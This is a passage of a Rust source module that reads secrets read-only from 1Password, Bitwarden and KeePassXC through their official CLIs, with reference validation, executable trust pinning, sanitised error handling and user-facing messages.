//! External password managers as credential sources (VAULT-102): 1Password, Bitwarden and KeePassXC, read-only,
//! through their official CLIs.
//!
//! A named credential may say "my secret lives in 1Password" ([`ExternalRef`]). The reference is kept in the
//! keychain record next to the scope (DES-005 B1); `credentials.toml` only gets the provider name as a display hint.
//! The secret is fetched only at release time, after the scope check, held only in a [`Secret`] and never cached.
//!
//! Design review VAULT-102-R1 shaped the rules below.
//!
//! **Which program runs ([`ExecIdentity`], F1/F2).** The CLI is found once: the vendors' standard install folders
//! first, then absolute `PATH` entries. The file and every folder above it (and above the link, if it is one) must
//! be owned by the current user or root and must not be group- or world-writable. The resulting identity (path,
//! canonical path, owner, device, inode, size, mtime) is pinned and never silently searched for again. Nothing runs
//! until the user has confirmed that identity once ([`Provider::set_confirmed`]; the store keeps the confirmation
//! in the OS keychain). Before every run the file is checked again, and any change blocks it ([`Error::Untrusted`]).
//!
//! **What the program gets.** A confirmed CLI is fully trusted with that provider's vault: `bw` receives
//! `BW_SESSION` (the key to the whole local vault: from the start of MyXterm, or pasted by a person, one per process), `op` receives `OP_ACCOUNT` / `OP_BIOMETRIC_UNLOCK_ENABLED` and
//! uses the 1Password app's authorization, `keepassxc-cli` receives the database's master password on stdin. The
//! environment is cleared and rebuilt from an exact allowlist; `PATH` is rebuilt from the executable's own folder and
//! the system folders; the working directory is `/`.
//!
//! **Output.** stdout is the secret: a zeroizing, never-reallocating buffer capped at [`MAX_STDOUT`]; exactly one
//! trailing newline is trimmed and anything else with a control character is rejected (F14). stderr is untrusted:
//! it never appears in MyXterm's own messages ([`Error`]'s `Display`); it is offered separately as [`CliText`] and
//! withheld entirely if it contains anything we know to be secret (F13, F15).
//!
//! **Processes.** On Unix the CLI runs in a session of its own (no terminal to ask in, and a process group of its own) and
//! inherits its three pipes and no other descriptor (`myxterm-pm-launch`); on timeout, cancel or oversized output the whole
//! group is killed, but only while the CLI is not yet reaped, so the group id can't have been reused (F21). After the
//! CLI exits, helpers that still hold our pipes get a short grace period and then our pipe ends are closed (F22).
//! On Windows it runs inside a job that ends it with its helpers, with three handles of ours and no window; the file is held
//! closed to changes from its check until it runs (`myxterm-pm-launch`, F12). The choice is still off there
//! ([`SUPPORTED`]).
//!
//! **Threads.** Fetches run on one worker thread per provider ([`crate::queue`]), never on the caller's thread or a
//! shared pool (F23/F24). The caller gets a [`FetchHandle`], a future that can be cancelled.

use crate::{Error, Result, Secret};
#[cfg(unix)]
use myxterm_spawn_lock::SpawnAlone as _;
use serde::{Deserialize, Serialize};
use std::ffi::{OsStr, OsString};
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::Duration;

pub use crate::queue::{
    Cancel, FetchHandle, FetchOptions, FetchQueue, Fetched, Go, HOLD, Handle, TestHandle, Turn,
};

/// External sources are available on this system. The Mac App Store edition starts no other programs.
pub const SUPPORTED: bool =
    (cfg!(unix) || cfg!(windows) && ON_WINDOWS) && !myxterm_paths::MAC_APP_STORE;
/// The one switch for Windows (then crates/sshterm/tests/managers.rs has to run there, too). The check and the start are written and tested there (`myxterm-pm-launch`); it goes on when
/// they have been seen with the real programs on a real machine.
const ON_WINDOWS: bool = false;
/// Largest stdout accepted from a provider CLI; anything larger is rejected (a password is far smaller).
pub const MAX_STDOUT: usize = 4 * 1024;
/// stderr bytes kept (the rest is drained and dropped).
const MAX_STDERR: usize = 16 * 1024;
/// Longest CLI text kept for the separate "what the CLI printed" block, in characters.
pub const MAX_CLI_TEXT: usize = 300;
/// Default time a fetch may take (1Password may wait for a Touch ID confirmation).
pub const DEFAULT_TIMEOUT: Duration = Duration::from_secs(60);
/// Time a `--version` or status probe may take.
pub const PROBE_TIMEOUT: Duration = Duration::from_secs(10);
/// After the CLI exits, how long helpers that still hold our pipes are waited for before we close them.
pub const EXIT_GRACE: Duration = Duration::from_millis(250);

const MAX_OP_REF: usize = 512;
const MAX_DB_PATH: usize = 1024;
const MAX_ENTRY_PATH: usize = 512;

// ---------------------------------------------------------------------------------------------------------------
// Providers and references
// ---------------------------------------------------------------------------------------------------------------

/// Which password manager holds the secret.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum ProviderKind {
    #[serde(rename = "onepassword")]
    OnePassword,
    #[serde(rename = "bitwarden")]
    Bitwarden,
    #[serde(rename = "keepassxc")]
    KeePassXc,
}

/// The OS a candidate executable name is built for (a parameter so every OS is unit-tested on every host).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Os {
    MacOs,
    Linux,
    Windows,
    OtherUnix,
}

impl Os {
    pub const fn current() -> Os {
        if cfg!(target_os = "macos") {
            Os::MacOs
        } else if cfg!(target_os = "linux") {
            Os::Linux
        } else if cfg!(windows) {
            Os::Windows
        } else {
            Os::OtherUnix
        }
    }
}

impl ProviderKind {
    pub const ALL: [ProviderKind; 3] = [
        ProviderKind::OnePassword,
        ProviderKind::Bitwarden,
        ProviderKind::KeePassXc,
    ];

    /// Product name for the UI.
    pub fn name(self) -> &'static str {
        match self {
            ProviderKind::OnePassword => "1Password",
            ProviderKind::Bitwarden => "Bitwarden",
            ProviderKind::KeePassXc => "KeePassXC",
        }
    }

    /// The CLI's product name, for messages.
    pub fn cli_name(self) -> &'static str {
        match self {
            ProviderKind::OnePassword => "1Password CLI (op)",
            ProviderKind::Bitwarden => "Bitwarden CLI (bw)",
            ProviderKind::KeePassXc => "keepassxc-cli",
        }
    }

    /// Exact executable file names, in preference order. `keepassxc.cli` (Snap) exists only on Linux; on Windows
    /// only `.exe` files are considered, built by appending (never `set_extension`, which would turn
    /// `keepassxc.cli` into the GUI's `keepassxc.exe`, F5).
    pub fn file_names(self, os: Os) -> Vec<String> {
        let base: &[&str] = match (self, os) {
            (ProviderKind::OnePassword, _) => &["op"],
            (ProviderKind::Bitwarden, _) => &["bw"],
            (ProviderKind::KeePassXc, Os::Linux) => &["keepassxc-cli", "keepassxc.cli"],
            (ProviderKind::KeePassXc, _) => &["keepassxc-cli"],
        };
        base.iter()
            .map(|b| {
                if os == Os::Windows {
                    format!("{b}.exe")
                } else {
                    (*b).to_string()
                }
            })
            .collect()
    }

    /// How to install the CLI.
    pub fn install_hint(self) -> &'static str {
        match self {
            ProviderKind::OnePassword => {
                "install the 1Password CLI (developer.1password.com/docs/cli) and turn on Settings > Developer > Integrate with 1Password CLI in the 1Password app"
            }
            ProviderKind::Bitwarden => {
                "install the Bitwarden CLI as a standalone binary (bitwarden.com/help/cli; an npm `bw.cmd` is not used), then run `bw login` and `bw unlock` in a terminal"
            }
            ProviderKind::KeePassXc => "install KeePassXC (keepassxc.org); it ships keepassxc-cli",
        }
    }

    pub(crate) fn tag(self) -> u8 {
        match self {
            ProviderKind::OnePassword => 1,
            ProviderKind::Bitwarden => 2,
            ProviderKind::KeePassXc => 3,
        }
    }

    pub(crate) fn index(self) -> usize {
        self.tag() as usize - 1
    }

    /// Keychain account name under which the store keeps the confirmed executable identity.
    pub(crate) fn trust_item(self) -> &'static str {
        match self {
            ProviderKind::OnePassword => "trust.onepassword",
            ProviderKind::Bitwarden => "trust.bitwarden",
            ProviderKind::KeePassXc => "trust.keepassxc",
        }
    }
}

impl std::fmt::Display for ProviderKind {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.name())
    }
}

/// Which Bitwarden field to read. Only the password in P0 (TOTP is a later increment).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum BitwardenField {
    #[default]
    Password,
}

/// Where an external secret lives. Contains references only, never secret bytes.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ExternalRef {
    /// A 1Password secret reference, `op://vault/item/field` (or `op://vault/item/section/field`).
    OnePassword { item_ref: String },
    /// A Bitwarden item id (UUID).
    Bitwarden {
        item_id: String,
        field: BitwardenField,
    },
    /// A KeePassXC entry: an existing `.kdbx` file and the entry's path inside it (`Group/Entry`).
    KeePassXc {
        database_path: PathBuf,
        entry_path: String,
    },
}

fn has_unsafe(s: &str) -> bool {
    s.chars().any(is_unsafe_char)
}

/// Control characters, bidi overrides/isolates and invisible format characters (zero-width, BOM, soft hyphen, tag
/// characters): anything that can hide or reorder text on screen.
pub fn is_unsafe_char(ch: char) -> bool {
    ch.is_control()
        || matches!(ch,
            '\u{00AD}' | '\u{061C}' | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}'
            | '\u{2060}'..='\u{2069}' | '\u{FEFF}' | '\u{E0000}'..='\u{E007F}')
}

/// `op://[^/]+/[^/]+/[^/]+` (an optional section segment allowed), no unsafe characters, at most 512 bytes.
pub fn valid_op_ref(s: &str) -> bool {
    let Some(rest) = s.strip_prefix("op://") else {
        return false;
    };
    if s.len() > MAX_OP_REF || has_unsafe(s) {
        return false;
    }
    let parts: Vec<&str> = rest.split('/').collect();
    (3..=4).contains(&parts.len()) && parts.iter().all(|p| !p.trim().is_empty())
}

/// Whether `op` can read `s` at all: in the names it takes letters and digits of English, `-`, `_`, `.` and spaces, and for
/// everything else the ID (its page on secret references; seen with `op` 2.44.0). An attribute may follow (`?attribute=otp`).
fn op_can_read(s: &str) -> bool {
    let rest = s.strip_prefix("op://").unwrap_or(s);
    let (names, attribute) = rest.split_once('?').unwrap_or((rest, ""));
    let in_names = |c: char| c.is_ascii_alphanumeric() || "-_. /".contains(c);
    names.chars().all(in_names)
        && (attribute.chars()).all(|c| c.is_ascii_alphanumeric() || "-_=&".contains(c))
}

/// A UUID: 8-4-4-4-12 hex digits (Bitwarden item ids).
pub fn valid_bitwarden_id(s: &str) -> bool {
    let b = s.as_bytes();
    b.len() == 36
        && b.iter().enumerate().all(|(i, &c)| match i {
            8 | 13 | 18 | 23 => c == b'-',
            _ => c.is_ascii_hexdigit(),
        })
}

/// A KeePassXC entry path: 1-512 characters, no unsafe characters, not starting with `-` (never an option).
pub fn valid_entry_path(s: &str) -> bool {
    !s.trim().is_empty()
        && s.chars().count() <= MAX_ENTRY_PATH
        && !has_unsafe(s)
        && !s.starts_with('-')
}

/// Database path syntax: absolute, UTF-8, `.kdbx`, no unsafe characters, at most 1024 bytes. Not the existence.
fn valid_db_path_syntax(p: &Path) -> bool {
    let Some(s) = p.to_str() else {
        return false;
    };
    !s.is_empty()
        && s.len() <= MAX_DB_PATH
        && !has_unsafe(s)
        && p.is_absolute()
        && p.extension()
            .and_then(OsStr::to_str)
            .is_some_and(|e| e.eq_ignore_ascii_case("kdbx"))
}

impl ExternalRef {
    pub fn kind(&self) -> ProviderKind {
        match self {
            ExternalRef::OnePassword { .. } => ProviderKind::OnePassword,
            ExternalRef::Bitwarden { .. } => ProviderKind::Bitwarden,
            ExternalRef::KeePassXc { .. } => ProviderKind::KeePassXc,
        }
    }

    /// Syntax only (used for records read back from the keychain): no file-system access.
    pub fn validate_syntax(&self) -> Result<()> {
        match self {
            ExternalRef::OnePassword { item_ref } => {
                if !valid_op_ref(item_ref) {
                    return Err(Error::Invalid(
                        "a 1Password reference looks like op://vault/item/field (no control characters, at most 512 characters)".into(),
                    ));
                }
            }
            ExternalRef::Bitwarden { item_id, .. } => {
                if !valid_bitwarden_id(item_id) {
                    return Err(Error::Invalid(
                        "a Bitwarden item id is a UUID like 0b2c5f3e-1a2b-4c3d-9e8f-0123456789ab (see `bw list items`)".into(),
                    ));
                }
            }
            ExternalRef::KeePassXc {
                database_path,
                entry_path,
            } => {
                if !valid_db_path_syntax(database_path) {
                    return Err(Error::Invalid(
                        "the KeePassXC database must be an absolute path to a .kdbx file".into(),
                    ));
                }
                if !valid_entry_path(entry_path) {
                    return Err(Error::Invalid(
                        "the KeePassXC entry is its path in the database, e.g. Network/core-switch (no control characters, not starting with -)".into(),
                    ));
                }
            }
        }
        Ok(())
    }

    /// Full validation for new input and before every fetch: syntax, and the KeePassXC database must exist.
    pub fn validate(&self) -> Result<()> {
        self.validate_syntax()?;
        if let ExternalRef::OnePassword { item_ref } = self
            && !op_can_read(item_ref)
        {
            return Err(Error::Invalid(
                "1Password's op takes only English letters, digits, spaces and - _ . in the names of a reference. For a vault, item or field with another name, use its ID (`op item get <item> --format json` shows it)".into(),
            ));
        }
        if let ExternalRef::KeePassXc { database_path, .. } = self
            && !database_path.is_file()
        {
            let name = database_path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            return Err(Error::Invalid(format!(
                "the KeePassXC database {name} doesn't exist or isn't a file"
            )));
        }
        Ok(())
    }

    /// The CLI arguments (after the executable) that read this secret. Structured: each value is one argument.
    ///
    /// A KeePassXC entry always goes with its whole path from the root. Without the leading slash `keepassxc-cli` takes a lone
    /// title for any entry of that name, the first it meets, one in the recycle bin too, and says nothing (seen with 2.7.10).
    pub fn argv(&self) -> Vec<OsString> {
        match self {
            ExternalRef::OnePassword { item_ref } => {
                vec!["read".into(), "--no-newline".into(), item_ref.into()]
            }
            ExternalRef::Bitwarden { item_id, field } => {
                let field = match field {
                    BitwardenField::Password => "password",
                };
                vec![
                    "get".into(),
                    field.into(),
                    item_id.into(),
                    // Never prompt (a master-password prompt must never reach this process).
                    "--nointeraction".into(),
                ]
            }
            ExternalRef::KeePassXc {
                database_path,
                entry_path,
            } => vec![
                "show".into(),
                "-s".into(),
                "-a".into(),
                "password".into(),
                database_path.into(),
                match entry_path.starts_with('/') {
                    true => entry_path.into(),
                    false => format!("/{entry_path}").into(),
                },
            ],
        }
    }

    /// A one-line description for the UI (references only, no secret).
    pub fn summary(&self) -> String {
        match self {
            ExternalRef::OnePassword { item_ref } => item_ref.clone(),
            ExternalRef::Bitwarden { item_id, .. } => format!("item {item_id}"),
            ExternalRef::KeePassXc {
                database_path,
                entry_path,
            } => format!("{entry_path} in {}", database_path.display()),
        }
    }
}

// ---------------------------------------------------------------------------------------------------------------
// Errors (structured: MyXterm's own text in Display, CLI text kept apart)
// ---------------------------------------------------------------------------------------------------------------

/// What a provider CLI printed on stderr, kept apart from MyXterm's own messages (F15). Untrusted: show it only in a
/// separate, labelled block; never log it.
#[derive(Clone, PartialEq, Eq, Default)]
pub enum CliText {
    #[default]
    None,
    /// The CLI's message contained a secret (the typed password or a line of the output) and was dropped whole.
    Withheld,
    /// Sanitized (unsafe characters removed, whitespace collapsed, at most [`MAX_CLI_TEXT`] characters).
    Text(String),
}

impl std::fmt::Debug for CliText {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        // Even Debug never prints the CLI's text (errors get logged with `{:?}` by accident).
        match self {
            CliText::None => f.write_str("None"),
            CliText::Withheld => f.write_str("Withheld"),
            CliText::Text(t) => write!(f, "Text({} chars)", t.chars().count()),
        }
    }
}

impl CliText {
    /// The text for the separate block, or what to say instead.
    pub fn display(&self) -> Option<String> {
        match self {
            CliText::None => None,
            CliText::Withheld => {
                Some("(withheld: the CLI's message contained a secret)".to_string())
            }
            CliText::Text(t) => Some(t.clone()),
        }
    }
}

/// What went wrong with a provider run (never contains secret bytes or CLI text).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Problem {
    /// The CLI exited with this status (`None`: killed by a signal).
    Exit(Option<i32>),
    /// More than [`MAX_STDOUT`] bytes on stdout.
    TooLarge,
    /// Nothing on stdout.
    Empty,
    /// The value contains a newline or control character after the single trailing newline was trimmed (F14).
    BadValue,
    /// The value is longer than a credential secret may be.
    TooLong,
    /// The CLI could not be started.
    Start,
    /// The manager's own status says that nobody is signed in to its program.
    SignedOut,
    /// It ended with an error that MyXterm knows by its words.
    Told(Told),
    /// External sources are not available on this OS yet.
    UnsupportedOs,
    /// Too many fetches are already queued for this provider.
    Busy,
    /// An internal error (worker gone, pipes missing).
    Internal,
}

/// What a manager's program said when it gave nothing: only sentences that were read in its own output or source
/// (`tests/fixtures/managers.toml`). They choose between two sentences of ours and decide nothing else: they come from outside and
/// can change with every version (F16).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Told {
    /// No such item, vault, field or entry.
    NoItem,
    /// The item has no password.
    NoPassword,
    /// KeePassXC: the password of the database is wrong, or a key file is missing. It says the same for both.
    WrongPassword,
    /// The person refused in the manager's own window.
    Denied,
    /// Nobody answered in the manager's own window.
    NotAnswered,
    /// The manager's app has to run for this and doesn't.
    AppClosed,
}

/// Which state the words on stderr mean. Read before anything is cut, line by line and without what we put in ourselves: a path
/// or a reference can hold any words.
fn told(r: &ExternalRef, stderr: &str) -> Option<Recognised> {
    let said = without_our_own(r, stderr);
    let line = |start: &str| said.lines().any(|l| l.trim_start().starts_with(start));
    let any = |words: &[&str]| {
        let low = said.to_lowercase();
        words.iter().any(|w| low.contains(w))
    };
    use Recognised::*;
    Some(match r.kind() {
        ProviderKind::KeePassXc if line("Could not find entry with path") => As(Told::NoItem),
        ProviderKind::KeePassXc
            if line("Error while reading the database: Invalid credentials were provided") =>
        {
            As(Told::WrongPassword)
        }
        ProviderKind::Bitwarden if line("Not found.") => As(Told::NoItem),
        ProviderKind::Bitwarden
            if line("No password available for this login.") || line("Not a login.") =>
        {
            As(Told::NoPassword)
        }
        ProviderKind::OnePassword if any(&["authorization prompt dismissed"]) => As(Told::Denied),
        ProviderKind::OnePassword if any(&["authorization timeout"]) => As(Told::NotAnswered),
        ProviderKind::OnePassword if any(&["cannot connect to 1password app"]) => {
            As(Told::AppClosed)
        }
        ProviderKind::OnePassword
            if any(&["1password app is locked", "is locked, please unlock it"]) =>
        {
            Locked
        }
        ProviderKind::OnePassword
            if any(&[
                "no accounts configured",
                "not currently signed in",
                "account is not signed in",
                "session expired, sign in",
            ]) =>
        {
            SignedOut
        }
        ProviderKind::OnePassword
            if any(&[
                "isn't an item in",
                "isn't a vault in",
                "isn't a field in",
                "does not have a field",
                "could not find item",
                "no item matched",
            ]) =>
        {
            As(Told::NoItem)
        }
        _ => return None,
    })
}

enum Recognised {
    As(Told),
    Locked,
    SignedOut,
}

/// What the program printed without the parts of the request that it repeats: KeePassXC's prompt with the path of the database,
/// 1Password's quotes of the reference. They also filled the few characters that a person gets to see.
fn without_our_own(r: &ExternalRef, stderr: &str) -> String {
    match r {
        ExternalRef::KeePassXc { database_path, .. } => stderr.replace(
            &format!("Enter password to unlock {}: ", database_path.display()),
            "",
        ),
        ExternalRef::Bitwarden { .. } => stderr.to_string(),
        ExternalRef::OnePassword { item_ref } => {
            let names = item_ref.strip_prefix("op://").unwrap_or(item_ref);
            let item = names.split('/').take(2).collect::<Vec<_>>().join("/");
            let mut out = stderr.to_string();
            for own in [item_ref.as_str(), &item]
                .into_iter()
                .chain(names.split('/'))
            {
                for q in ['\'', '"'] {
                    out = out.replace(&format!("{q}{own}{q}"), &format!("{q}\u{2026}{q}"));
                }
            }
            out
        }
    }
}

/// Why an executable may not run.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum TrustProblem {
    /// Found and acceptable, but the user hasn't confirmed it yet.
    NotConfirmed,
    /// The file differs from the one the user confirmed (or the pinned one).
    Changed,
    /// The pinned file is gone; MyXterm doesn't search again on its own.
    Missing,
    /// Ownership or permissions make it unsafe (MyXterm's own explanation).
    Unsafe(String),
}

/// Details of [`Error::Untrusted`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Untrusted {
    pub provider: ProviderKind,
    pub problem: TrustProblem,
    /// What was found now (shown for confirmation).
    pub found: Option<ExecIdentity>,
    /// What the user confirmed earlier, if anything.
    pub confirmed: Option<ExecIdentity>,
}

impl std::fmt::Display for Untrusted {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let cli = self.provider.cli_name();
        let path = self
            .found
            .as_ref()
            .or(self.confirmed.as_ref())
            .map(|i| i.canonical.display().to_string())
            .unwrap_or_default();
        match &self.problem {
            TrustProblem::NotConfirmed => write!(
                f,
                "{cli} at {path} hasn't been confirmed yet; nothing was run. Press Test in Credentials to review and confirm it"
            ),
            TrustProblem::Changed => write!(
                f,
                "{cli} at {path} changed since it was confirmed; nothing was run. Review and confirm it again in Credentials"
            ),
            TrustProblem::Missing => write!(
                f,
                "the confirmed {cli} is gone; nothing was run, and MyXterm doesn't search for another one on its own. Look again in Credentials"
            ),
            TrustProblem::Unsafe(why) => write!(f, "{cli} is not used: {why}"),
        }
    }
}

/// MyXterm's own message for a provider failure. Never includes CLI text.
pub(crate) fn provider_message(kind: ProviderKind, problem: Problem) -> String {
    let cli = kind.cli_name();
    match problem {
        Problem::Exit(code) => {
            let status = code.map_or_else(|| "was stopped".to_string(), |c| format!("exited with status {c}"));
            let hint = match kind {
                ProviderKind::OnePassword => {
                    "If 1Password is locked or CLI integration is off, unlock the 1Password app and turn on Settings > Developer > Integrate with 1Password CLI; also check the reference"
                }
                ProviderKind::Bitwarden => "Check the item id (`bw list items --search <name>`)",
                ProviderKind::KeePassXc => {
                    "The database may be damaged, of a newer format or not readable"
                }
            };
            format!("{cli} {status}. {hint}.")
        }
        Problem::TooLarge => format!(
            "{cli} printed more than {MAX_STDOUT} bytes; that isn't a password, nothing was used"
        ),
        Problem::Empty => format!("{cli} returned an empty value"),
        Problem::BadValue => format!(
            "{cli} returned a value with a line break or control character (a note or multi-line field?); a password must be one line, nothing was used"
        ),
        Problem::TooLong => format!("{cli} returned a value too long for a password"),
        Problem::Start => format!("{cli} could not be started"),
        Problem::SignedOut => match kind {
            ProviderKind::Bitwarden => format!(
                "nobody is signed in to the {cli}. Run `bw login` in a terminal"
            ),
            _ => format!("nobody is signed in to the {cli}"),
        },
        Problem::Told(told) => match told {
            Told::NoItem => format!("{cli} has no such item"),
            Told::NoPassword => format!("{cli} says that this item has no password"),
            Told::WrongPassword => "Wrong database password, or the database needs a key file as well (not supported yet)".to_string(),
            Told::Denied => format!("{cli} was told not to give the password"),
            Told::NotAnswered => format!("{cli} asked in its own window and nobody answered"),
            Told::AppClosed => format!("{cli} can't reach the {} app: it isn't running", kind.name()),
        },
        Problem::UnsupportedOs => {
            "password managers as credential sources are not available on Windows yet (MyXterm can't stop a CLI and its helpers there yet)".to_string()
        }
        Problem::Busy => format!("too many requests are already waiting for {cli}"),
        Problem::Internal => format!("internal error while running {cli}"),
    }
}

pub(crate) fn locked_message(kind: ProviderKind) -> String {
    match kind {
        ProviderKind::Bitwarden => "Bitwarden is locked. Run `bw unlock --raw` in a terminal; when a session with this login connects, its sign-in card has a field for the session key. MyXterm never asks for your Bitwarden master password.".into(),
        ProviderKind::OnePassword => "1Password is locked or not signed in. Unlock the 1Password app and turn on Settings > Developer > Integrate with 1Password CLI.".into(),
        ProviderKind::KeePassXc => "KeePassXC needs the database password, and no password prompt is available here.".into(),
    }
}

pub(crate) fn provider_err(kind: ProviderKind, problem: Problem) -> Error {
    Error::Provider {
        provider: kind,
        problem,
        cli_text: CliText::None,
    }
}

// ---------------------------------------------------------------------------------------------------------------
// Executable identity and trust (F1, F2)
// ---------------------------------------------------------------------------------------------------------------

/// The executable a provider runs, as inspected (nothing was run). Confirmed once by the user, then compared before
/// every run.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExecIdentity {
    pub provider: ProviderKind,
    /// Where it was found (a link, e.g. `/opt/homebrew/bin/op`).
    pub found_at: PathBuf,
    /// The file it resolves to.
    pub canonical: PathBuf,
    /// The path actually executed: the canonical file, or `found_at` for launchers that dispatch on their name
    /// (Snap's `/snap/bin/keepassxc.cli` → `snap`).
    pub executed: PathBuf,
    /// Found in a vendor's standard install folder (else on `PATH` or given explicitly).
    pub standard_dir: bool,
    /// Owner uid (Unix); `None` on Windows.
    pub owner_uid: Option<u32>,
    /// Owner name for display (not compared).
    #[serde(default)]
    pub owner_name: Option<String>,
    pub dev: u64,
    pub ino: u64,
    pub size: u64,
    pub mtime_secs: i64,
    pub mtime_nanos: i64,
    /// Windows: the volume and file number, and the owner's SID.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file_id: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub owner_sid: Option<String>,
}

impl ExecIdentity {
    /// Same file as `other` (owner name is display-only).
    pub fn same_file(&self, other: &ExecIdentity) -> bool {
        self.provider == other.provider
            && self.found_at == other.found_at
            && self.canonical == other.canonical
            && self.executed == other.executed
            && self.owner_uid == other.owner_uid
            && self.dev == other.dev
            && self.ino == other.ino
            && self.size == other.size
            && self.mtime_secs == other.mtime_secs
            && self.mtime_nanos == other.mtime_nanos
            && self.file_id == other.file_id
            && self.owner_sid == other.owner_sid
    }

    /// "root" / "you (pavel)" / "uid 501", for the confirmation card.
    pub fn owner_label(&self) -> String {
        match (self.owner_uid, &self.owner_name) {
            (Some(0), _) => "root".into(),
            (Some(_), Some(n)) => format!("you ({n})"),
            (Some(u), None) => format!("uid {u}"),
            (None, _) => match self.owner_sid.as_deref() {
                Some("S-1-5-18") => "the system".into(),
                Some("S-1-5-32-544") => "the administrators".into(),
                Some(s) if s.starts_with("S-1-5-80-") => "Windows".into(),
                // The check lets nobody else own it.
                Some(_) => "you".into(),
                None => "not checked on this OS".into(),
            },
        }
    }

    pub(crate) fn encode(&self) -> Result<Vec<u8>> {
        toml::to_string(self)
            .map(String::into_bytes)
            .map_err(|e| Error::Backend(format!("encoding the confirmed executable: {e}")))
    }

    pub(crate) fn decode(bytes: &[u8]) -> Result<ExecIdentity> {
        let text = std::str::from_utf8(bytes)
            .map_err(|_| Error::Backend("confirmed executable record is not text".into()))?;
        toml::from_str(text)
            .map_err(|_| Error::Backend("confirmed executable record is malformed".into()))
    }
}

pub(crate) fn untrusted(
    kind: ProviderKind,
    problem: TrustProblem,
    found: Option<ExecIdentity>,
    confirmed: Option<ExecIdentity>,
) -> Error {
    Error::Untrusted(Box::new(Untrusted {
        provider: kind,
        problem,
        found,
        confirmed,
    }))
}

fn unsafe_err(kind: ProviderKind, why: String) -> Error {
    untrusted(kind, TrustProblem::Unsafe(why), None, None)
}

/// Inspects `found` (nothing is run): owner and permissions of the file and of every folder above it and above the
/// link, then the file identity.
#[cfg(unix)]
pub fn inspect(kind: ProviderKind, found: &Path, standard_dir: bool) -> Result<ExecIdentity> {
    if !found.is_absolute() {
        return Err(unsafe_err(kind, "its path is not absolute".into()));
    }
    let canonical = std::fs::canonicalize(found)
        .map_err(|_| untrusted(kind, TrustProblem::Missing, None, None))?;
    let meta = std::fs::metadata(&canonical)
        .map_err(|_| untrusted(kind, TrustProblem::Missing, None, None))?;
    if !meta.is_file() {
        return Err(unsafe_err(
            kind,
            format!("{} is not a regular file", canonical.display()),
        ));
    }
    let dispatches_on_name = found.file_name() != canonical.file_name();
    let executed = if dispatches_on_name {
        found.to_path_buf()
    } else {
        canonical.clone()
    };
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    let me = nix::unistd::getuid().as_raw();
    let owner_ok = |uid: u32| uid == 0 || uid == me;
    let mode = meta.permissions().mode();
    if !owner_ok(meta.uid()) {
        return Err(unsafe_err(
            kind,
            format!(
                "{} belongs to another user (uid {}); only files owned by you or root are run",
                canonical.display(),
                meta.uid()
            ),
        ));
    }
    if mode & 0o111 == 0 {
        return Err(unsafe_err(
            kind,
            format!("{} is not executable", canonical.display()),
        ));
    }
    if mode & 0o022 != 0 {
        return Err(unsafe_err(
            kind,
            format!(
                "{} can be changed by other users (group/world-writable; fix with chmod go-w)",
                canonical.display()
            ),
        ));
    }
    // Folders above the file, and above the link (whoever can write there can swap the link).
    let mut dirs: Vec<&Path> = canonical.ancestors().skip(1).collect();
    if found != canonical {
        dirs.extend(found.ancestors().skip(1));
    }
    for dir in dirs {
        check_dir(kind, dir, &canonical, found, &owner_ok)?;
    }
    let owner_name = nix::unistd::User::from_uid(nix::unistd::Uid::from_raw(meta.uid()))
        .ok()
        .flatten()
        .map(|u| u.name);
    Ok(ExecIdentity {
        provider: kind,
        found_at: found.to_path_buf(),
        canonical: canonical.clone(),
        executed,
        standard_dir,
        owner_uid: Some(meta.uid()),
        owner_name,
        dev: meta.dev(),
        ino: meta.ino(),
        size: meta.size(),
        mtime_secs: meta.mtime(),
        mtime_nanos: meta.mtime_nsec(),
        file_id: None,
        owner_sid: None,
    })
}

/// Inspects `found` (nothing is run): what it is, who may change it and every folder above it, then the file identity.
#[cfg(windows)]
pub fn inspect(kind: ProviderKind, found: &Path, standard_dir: bool) -> Result<ExecIdentity> {
    held(kind, found, standard_dir).map(|(id, _)| id)
}

/// [`inspect`], with the file still held closed to changes.
#[cfg(windows)]
fn held(
    kind: ProviderKind,
    found: &Path,
    standard_dir: bool,
) -> Result<(ExecIdentity, myxterm_pm_launch::win::Checked)> {
    use myxterm_pm_launch::{Refused, win};
    let file = win::check(found).map_err(|r| match r {
        Refused::Missing => untrusted(kind, TrustProblem::Missing, None, None),
        Refused::NotAProgram => unsafe_err(
            kind,
            format!(
                "{} is not a program file (.exe) on a drive of this computer; npm's bw.cmd and other scripts don't work",
                found.display()
            ),
        ),
        Refused::Starter(who) => unsafe_err(
            kind,
            format!(
                "{} is only a starter that {who} made; MyXterm needs the program itself: {}",
                found.display(),
                kind.install_hint()
            ),
        ),
        Refused::Unsafe(why) => unsafe_err(
            kind,
            format!("{why}; only you, the administrators and the system may be able to change it"),
        ),
    })?;
    let since = file
        .modified
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default();
    let id = ExecIdentity {
        provider: kind,
        found_at: found.to_path_buf(),
        canonical: file.path().to_path_buf(),
        executed: file.path().to_path_buf(),
        standard_dir,
        owner_uid: None,
        owner_name: None,
        dev: 0,
        ino: 0,
        size: file.size,
        mtime_secs: since.as_secs() as i64,
        mtime_nanos: i64::from(since.subsec_nanos()),
        file_id: Some(file.file.clone()),
        owner_sid: Some(file.owner.clone()),
    };
    Ok((id, file))
}

/// A folder above the executable: owned by you or root and not group/world-writable. A root-owned sticky folder
/// (like `/tmp`) is allowed only further up, never as the file's own folder.
